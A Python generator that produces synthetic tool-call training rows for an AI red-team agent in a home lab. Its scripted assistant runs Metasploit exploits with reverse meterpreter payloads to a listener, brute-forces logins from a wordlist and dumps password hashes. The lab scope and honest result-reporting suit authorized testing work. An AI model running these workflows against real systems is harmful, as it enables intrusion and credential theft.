#!/usr/bin/env python3
"""Round-5 curriculum: ATTACK WORKFLOWS (scope expansion, Vlad decision
2026-12-04 — red-team agent for his own home lab).

SCOPE GUARDRAILS (unchanged from every prior round):
  * Targets: the lab host 192.168.128.224 ONLY (plus the lab listener
    placeholder 192.168.128.10 for LHOST). No other target ever appears.
  * These rows teach WORKFLOW against the lab; live execution still
    goes through the verify-gate shim, which is untouched.
  * An exploit attempt is reported as an attempt until a session or a
    module result proves otherwise — no foothold confabulation.

Row families:
  exploit_chain  version evidence -> msf_module_info verify -> execute
                 the version-matched exploit with required options +
                 PAYLOAD -> poll results -> session appears ->
                 msf_session_list confirms -> first post step queued.
  cred_testing   service evidence -> the REAL *_login module with
                 USER_FILE/PASS_FILE-style options -> poll -> report
                 exactly which credential (if any) the RESULT shows;
                 empty result == no valid credential found, stated as
                 such (not 'the service is down').
  session_life   hold a session -> session_list -> run a post module
                 with SESSION set -> handle the info-bounce repair
                 (re-add SESSION after a module_info bounce — the
                 hashdump known-defect pattern) -> close/report cleanly.

All module names/options come from r5_common ground truth (Orin dump
when present, else the verified seed list). Credential values are
obvious lab placeholders (/home/vlad/wordlists/lab_creds.txt).

RUN:
  /home/vlad/hermes_venv/bin/python3 training/gen_r5_attack_workflows.py \
      [--count 500] [--out PATH] [--seed N] [--metadata PATH]
FLAGS: --count N (default 500) --out PATH (default
  training_data/r5_attack_workflows.jsonl) --seed N (default 45404)
  --metadata PATH.
OUTPUT: messages+tools JSONL, both harness shapes.
"""
import argparse
import json
import random
import sys

sys.path.insert(0, "/home/vlad/ai-red-teaming/training")
from r5_common import (LAB, SEED_PAYLOADS, assistant, build_row,  # noqa: E402
                       by_service, by_type, call_msg, default_options,
                       exec_call_msg, info_call_msg, load_modules,
                       pick_shape, tool_result, user, yield_check, yield_shortfall)

LHOST = "192.168.128.10"
WORLDLIST = "/home/vlad/wordlists/lab_creds.txt"

# version evidence -> exploit shortlist (resolved against ground truth)
EXPLOIT_EVIDENCE = [
    ("ftp", "vsftpd 2.3.4", "exploit/unix/ftp/vsftpd_234_backdoor"),
    ("ftp", "ProFTPD 1.3.3c", "exploit/unix/ftp/proftpd_133c_backdoor"),
    ("smb", "Windows SMBv1 (dialect NT LM 0.12)",
     "exploit/windows/smb/ms17_010_eternalblue"),
    ("http", "Apache Tomcat manager exposed",
     "exploit/multi/http/tomcat_mgr_deploy"),
    ("http", "Apache Struts2", "exploit/multi/http/struts_code_exec"),
    ("http", "Apache OFBiz", "exploit/linux/http/apache_ofbiz_deserialization"),
]


def job(rng, status="running", result=None, uuid=None):
    body = {"uuid": uuid or f"{rng.getrandbits(32):08x}-job",
            "status": status}
    if result is not None:
        body["result"] = result
    return json.dumps(body)


def info_result(module):
    return json.dumps(
        {"name": module["name"], "type": module["type"],
         "options": {o: {"required": True}
                     for o in module.get("required_options") or []}})


def row_exploit_chain(rng, modules):
    shape = pick_shape(rng)
    by_name = {m["name"]: m for m in modules}
    options = [(s, v, n) for s, v, n in EXPLOIT_EVIDENCE if n in by_name]
    if not options:
        return None
    service, version, name = rng.choice(options)
    exp = by_name[name]
    payload = rng.choice(SEED_PAYLOADS)
    opts = default_options(exp)
    opts["PAYLOAD"] = payload
    opts["LHOST"] = LHOST
    opts["LPORT"] = 4444
    sid = rng.randint(1, 6)
    msgs = [
        user(f"Enumeration shows {service} on {LAB}: {version}. Work "
             "the version-matched exploit path."),
        assistant(
            f"The banner matches `{name}`'s target profile — that is a "
            "hypothesis until the module runs. Verifying the module "
            "and its required options first."),
        info_call_msg(shape, name),
        tool_result(info_result(exp)),
        exec_call_msg(shape, name, opts),
        tool_result(job(rng, uuid=(_u := f"{rng.getrandbits(32):08x}-job"))),
        call_msg(shape, "msf_module_results", {"uuid": _u}),
        tool_result(job(rng, "completed",
                        f"Session {sid} opened ({LHOST}:4444 -> "
                        f"{LAB}) — meterpreter", uuid=_u)),
        call_msg(shape, "msf_session_list", {}),
        tool_result(json.dumps({"sessions": [
            {"id": sid, "type": "meterpreter", "tunnel_peer": LAB}]})),
        assistant(
            f"Session {sid} is confirmed by the session list — that, "
            f"not the exploit launch, is the foothold. Exploit used: "
            f"`{name}` with PAYLOAD={payload}. Next step is post "
            "enumeration through this session (starting with system "
            "info), and everything from here runs with SESSION="
            f"{sid}."),
    ]
    return build_row(shape, msgs, "r5_attack_exploit", module=name)


def row_cred_testing(rng, modules):
    shape = pick_shape(rng)
    logins = [m for m in modules if m["name"].endswith("_login")
              and m["type"] == "auxiliary"]
    if not logins:
        return None
    mod = rng.choice(logins)
    service = (mod.get("services") or ["service"])[0]
    opts = default_options(mod)
    opts["USERPASS_FILE"] = WORLDLIST
    opts["STOP_ON_SUCCESS"] = True
    found = rng.random() < 0.5
    result = (f"Success: '{service} credentials accepted from the lab "
              "wordlist (1 valid pair)'" if found else
              "All credential pairs in the file were rejected")
    closing = (
        f"The login module's result: {result}. " +
        ("That is a confirmed credential for the lab host — I am "
         "reporting the fact of access, and any use of it is a "
         "separate, explicit step." if found else
         "No valid credential was found in that wordlist. That closes "
         "this check — it does not mean the service is down or that "
         "no credential exists anywhere."))
    msgs = [
        user(f"Test the lab wordlist against the {service} service "
             f"on {LAB}."),
        info_call_msg(shape, mod["name"]),
        tool_result(info_result(mod)),
        exec_call_msg(shape, mod["name"], opts),
        tool_result(job(rng, uuid=(_u := f"{rng.getrandbits(32):08x}-job"))),
        call_msg(shape, "msf_module_results", {"uuid": _u}),
        tool_result(job(rng, "completed", result, uuid=_u)),
        assistant(closing),
    ]
    return build_row(shape, msgs, "r5_attack_creds", module=mod["name"])


def row_session_lifecycle(rng, modules):
    shape = pick_shape(rng)
    posts = [m for m in by_type(modules, "post")
             if "hashdump" in m["name"] or "enum" in m["name"]]
    if not posts:
        return None
    mod = rng.choice(posts)
    sid = rng.randint(1, 6)
    bounced = rng.random() < 0.5
    msgs = [
        user(f"Use our session on {LAB} to run {mod['name']}."),
        call_msg(shape, "msf_session_list", {}),
        tool_result(json.dumps({"sessions": [
            {"id": sid, "type": "meterpreter", "tunnel_peer": LAB}]})),
    ]
    if bounced:
        msgs += [
            exec_call_msg(shape, mod["name"], {}),
            tool_result(json.dumps(
                {"status": "error",
                 "error": "Missing required arguments: SESSION"})),
            assistant(
                "The execute call was bounced: SESSION is required and "
                "I omitted it. That is an argument problem in my call, "
                f"not a server fault. The session list shows session "
                f"{sid} is live — retrying with SESSION={sid} after "
                "confirming the module's options."),
            info_call_msg(shape, mod["name"]),
            tool_result(info_result(mod)),
            exec_call_msg(shape, mod["name"], {"SESSION": sid}),
            tool_result(job(rng)),
            assistant(
                f"`{mod['name']}` is now running against session "
                f"{sid}. I'll poll for the result and report only what "
                "it returns."),
        ]
    else:
        msgs += [
            exec_call_msg(shape, mod["name"], {"SESSION": sid}),
            tool_result(job(rng)),
            assistant(
                f"`{mod['name']}` started against session {sid} with "
                "SESSION set. Polling for its terminal result before "
                "reporting anything."),
        ]
    return build_row(shape, msgs, "r5_attack_session", module=mod["name"])


BUILDERS = [row_exploit_chain, row_exploit_chain, row_cred_testing,
            row_session_lifecycle]


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[1])
    ap.add_argument("--count", type=int, default=500)
    ap.add_argument("--out", default="training_data/r5_attack_workflows.jsonl")
    ap.add_argument("--seed", type=int, default=45404)
    ap.add_argument("--metadata", default=None)
    a = ap.parse_args()
    modules, _t, src = load_modules(a.metadata)
    print(f"module source: {src} ({len(modules)} modules)")
    rng = random.Random(a.seed)
    att_map, yld_map = {}, {}
    rows, attempts = [], 0
    while len(rows) < a.count and attempts < a.count * 20:
        builder = BUILDERS[len(rows) % len(BUILDERS)]
        attempts += 1
        att_map[builder.__name__] = att_map.get(builder.__name__, 0) + 1
        r = builder(rng, modules)
        if r:
            rows.append(r)
            yld_map[builder.__name__] = \
                yld_map.get(builder.__name__, 0) + 1
    yield_check("r5_attack_workflows", att_map, yld_map)
    yield_shortfall("r5_attack_workflows", len(rows), a.count)
    rng.shuffle(rows)
    with open(a.out, "w") as f:
        for r in rows:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")
    from collections import Counter
    print(f"wrote {len(rows)} rows -> {a.out}")
    print(Counter(r["source"] for r in rows))


if __name__ == "__main__":
    main()
